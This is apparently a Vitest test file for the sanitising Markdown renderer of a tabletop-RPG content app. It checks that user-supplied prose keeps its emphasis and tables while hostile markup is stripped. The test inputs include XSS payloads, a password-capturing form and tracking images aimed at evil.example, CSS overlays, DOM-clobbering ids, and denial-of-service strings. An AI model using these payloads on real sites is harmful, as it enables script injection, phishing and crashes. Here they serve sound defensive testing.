/*
 * The prose seam. Content is user-owned CSV, so it may carry Markdown AND raw HTML AND an injection
 * attempt in the same cell — these assert that emphasis survives and script does not, on both the
 * block renderer (article body) and the inline one (a spell's "at higher levels" / material line).
 */
import { describe, it, expect } from 'vitest';
import { renderContentMarkdown, renderContentMarkdownInline } from './markdown';

describe('renderContentMarkdown', () => {
	it('renders both emphasis spellings', () => {
		expect(renderContentMarkdown('_Magic Missile_')).toContain('<em>Magic Missile</em>');
		expect(renderContentMarkdown('*Magic Missile*')).toContain('<em>Magic Missile</em>');
		expect(renderContentMarkdown('**Ghouls**')).toContain('<strong>Ghouls</strong>');
	});

	// the 2024 stat blocks' ability rows: a header typed over twelve cells, the score's column blank
	it('renders an ability-score block as one table of twelve columns between two paragraphs', () => {
		const html = renderContentMarkdown(
			[
				'**Speed** 30 ft.',
				'',
				'| | | MOD | SAVE | | | MOD | SAVE | | | MOD | SAVE |',
				'|' + ' --- |'.repeat(12),
				'| STR | 14 | +2 | +2 | DEX | 13 | +1 | +1 | CON | 13 | +1 | +1 |',
				'| INT | 2 | −4 | −4 | WIS | 10 | +0 | +0 | CHA | 3 | −4 | −4 |',
				'',
				'**Senses** None',
			].join('\n'),
		);
		const doc = new DOMParser().parseFromString(html, 'text/html');
		expect(doc.querySelectorAll('table')).toHaveLength(1);
		expect(doc.querySelectorAll('th')).toHaveLength(12);
		expect(doc.querySelectorAll('tbody tr')).toHaveLength(2);
		expect(doc.querySelector('tbody tr td')?.textContent).toBe('STR');
		expect(doc.querySelector('table + p, div + p')?.textContent).toContain('Senses');
	});

	it('leaves an underscore inside a word alone', () => {
		expect(renderContentMarkdown('hit_die and spell_slot')).toContain('hit_die and spell_slot');
	});

	it('strips anything executable', () => {
		const html = renderContentMarkdown('<img src=x onerror="alert(1)"><script>alert(2)</script>ok');
		expect(html).not.toContain('onerror');
		expect(html).not.toContain('<script');
	});

	// Nothing here runs, and all of it deceives: a form posts what the reader types to a stranger, and
	// a style can draw over the app's own dialogs. DOMPurify's defaults keep every one of them.
	it('strips markup that deceives without executing', () => {
		const html = renderContentMarkdown(
			'<form action="https://evil.example"><input type="password"><button>Sync</button></form>' +
				'<style>body{display:none}</style>' +
				'<div style="position:fixed;inset:0">over</div>',
		);
		for (const gone of ['<form', '<input', '<button', '<style', 'style='])
			expect(html).not.toContain(gone);
		expect(html).toContain('over');
	});

	// A source prose names is fetched the moment the row is read. Only what travels with the page is
	// let through; a link is not a fetch and keeps its address.
	it('loads only what travels with the page, and leaves a link its address', () => {
		const html = renderContentMarkdown(
			'<img alt="remote" src="https://evil.example/pixel.png">' +
				'<img alt="inline" src="data:image/png;base64,iVBORw0KGgo=">' +
				'<img alt="own" src="/content/portrait.png">' +
				'<img alt="set" srcset="https://evil.example/2x.png 2x">' +
				'<svg><image href="https://evil.example/in.svg" /></svg>' +
				'<table background="https://evil.example/t.png"><tr><td background="https://evil.example/d.png">x</td></tr></table>' +
				'<a href="https://example.com/rules">rules</a>',
		);
		expect(html).not.toContain('evil.example');
		expect(html).toContain('alt="remote"');
		expect(html).toContain('src="data:image/png;base64,iVBORw0KGgo="');
		expect(html).toContain('src="/content/portrait.png"');
		expect(html).toContain('href="https://example.com/rules"');
	});

	it('drops data attributes and every class but the renderer’s own', () => {
		const html = renderContentMarkdown(
			'<p class="dialog-shell prose-break danger" data-action="delete">text</p>' +
				'<table><tr class="heading"><td>a</td></tr></table>',
		);
		expect(html).not.toContain('data-action');
		expect(html).not.toContain('dialog-shell');
		expect(html).not.toContain('heading');
		expect(html).toContain('class="prose-break"');
		expect(html).toContain('class="prose-table-scroll"');
	});

	it('keeps the classes the renderer adds itself', () => {
		expect(renderContentMarkdown('<table><tr><td>a</td></tr></table>')).toContain(
			'class="prose-table-scroll"',
		);
	});
});

describe('renderContentMarkdownInline', () => {
	// The bug this exists for: both of these cells were interpolated as plain text, so every spell
	// that used emphasis outside its body printed the syntax verbatim.
	it('renders emphasis that used to show literally', () => {
		expect(renderContentMarkdownInline('animate four **Ghouls**')).toContain(
			'<strong>Ghouls</strong>',
		);
		expect(renderContentMarkdownInline('as _Magic Missile_')).toContain('<em>Magic Missile</em>');
	});

	it('holds the inline fragment to the same policy as the article body', () => {
		const html = renderContentMarkdownInline(
			'a pinch of <form action="https://evil.example"><input></form>' +
				'<b style="position:fixed" class="danger" data-x="1">salt</b>' +
				'<img src="https://evil.example/p.png">',
		);
		for (const gone of ['<form', '<input', 'style=', 'class=', 'data-x', 'evil.example'])
			expect(html).not.toContain(gone);
		expect(html).toContain('<b>salt</b>');
	});

	it('stays inline — a one-line callout gets no block wrapper', () => {
		expect(renderContentMarkdownInline('a pinch of salt')).toBe('a pinch of salt');
	});

	it('strips anything executable', () => {
		expect(renderContentMarkdownInline('<a href="javascript:alert(1)">x</a>')).not.toContain(
			'javascript:',
		);
	});
});

/* audit-dec-18 P1, P4, P5, P6 — prose a pack ships that hung or crashed the screen showing it */
describe('prose the renderer cannot be trusted with', () => {
	const fast = (render: () => string, limit = 1500): string => {
		// the best of three: a busy machine slows one run, a hang is slow in every one
		let best = Infinity;
		let html = '';
		for (let run = 0; run < 3 && best >= limit; run++) {
			const started = performance.now();
			html = render();
			best = performance.now() - started;
		}
		// far under what a quadratic pass takes, far over a linear one
		expect(best).toBeLessThan(limit);
		return html;
	};

	it('a long run of newlines before a table renders at once', () => {
		const html = fast(() =>
			renderContentMarkdown(`a${'\n'.repeat(40_000)}<table><tr><td>x</td></tr></table>`),
		);
		expect(html).toContain('<table>');
	});

	it('prose nested thousands deep is shown as its text, not a crash', () => {
		const quotes = fast(() => renderContentMarkdown(`${'>'.repeat(50_000)} deep`));
		expect(quotes).toContain('deep');
		expect(quotes).not.toContain('<blockquote>');
		const list = fast(() => renderContentMarkdown(`${'- '.repeat(2_000)}deep`));
		expect(list).toContain('deep');
		const indented = Array.from({ length: 2_000 }, (_, i) => `${'  '.repeat(i)}- item`).join('\n');
		expect(fast(() => renderContentMarkdown(indented))).toContain('item');
	});

	it('ordinary nesting still renders as Markdown', () => {
		expect(renderContentMarkdown('> quoted\n\n- one\n  - two')).toContain('<blockquote>');
	});

	it('a long run of one emphasis character is literal text, quickly', () => {
		const run = '*'.repeat(50_000);
		expect(fast(() => renderContentMarkdown(run))).toContain('***');
		expect(fast(() => renderContentMarkdownInline(run))).toContain('***');
	});

	it('emphasis marks and table cells past what a page can hold are shown as text, quickly', () => {
		const marks = '*a_'.repeat(20_000);
		expect(fast(() => renderContentMarkdown(marks))).toContain('a_');
		expect(fast(() => renderContentMarkdownInline(marks))).toContain('a_');
		const table = `${'|a'.repeat(5_000)}|\n${'|-'.repeat(5_000)}|\n${'|\n'.repeat(500)}`;
		expect(fast(() => renderContentMarkdown(table))).not.toContain('<table>');
		// a page of prose over the length limit, spaces and all
		expect(fast(() => renderContentMarkdown(`a${' '.repeat(400_000)}b`))).toContain('b');
		// just under it, the slowest shape known: a bare link with entities after it. It takes about a
		// second by design, and twice the length would take four
		fast(() => renderContentMarkdown(`http://a${'&a;'.repeat(10_800)}!`), 4000);
	});

	it('an embedded image does not count toward the length of its article', () => {
		const image = `data:image/png;base64,${'A'.repeat(300_000)}`;
		const html = fast(() => renderContentMarkdown(`**A map**\n\n![map](${image})`));
		expect(html).toContain('<strong>A map</strong>');
		expect(html).toContain('<img');
		expect(html).toContain(image);
	});

	it('every embedded image comes back in its own place', () => {
		const [first, second] = ['Zmlyc3Q=', 'c2Vjb25k'].map((data) => `data:image/png;base64,${data}`);
		const html = renderContentMarkdown(`![one](${first}) and <img alt="two" src="${second}">`);
		expect(html).toMatch(new RegExp(`${first}.*and.*${second}`));
		expect(html).not.toContain('embedded-');
	});

	it('a long article of ordinary density still renders as Markdown', () => {
		const article = Array.from({ length: 200 }, (_, i) => `**Step ${i}.** _Do_ it.`).join('\n\n');
		expect(renderContentMarkdown(article)).toContain('<strong>Step 199.</strong>');
		const table = `| a | b |\n|---|---|\n${'| 1 | 2 |\n'.repeat(300)}`;
		expect(renderContentMarkdown(table)).toContain('<table>');
	});

	it('drops id and name, which would shadow a window global the app reads', () => {
		const html = renderContentMarkdown('<a id="isTauri" name="x" href="#a">link</a>');
		expect(html).not.toContain('id=');
		expect(html).not.toContain('name=');
	});
});
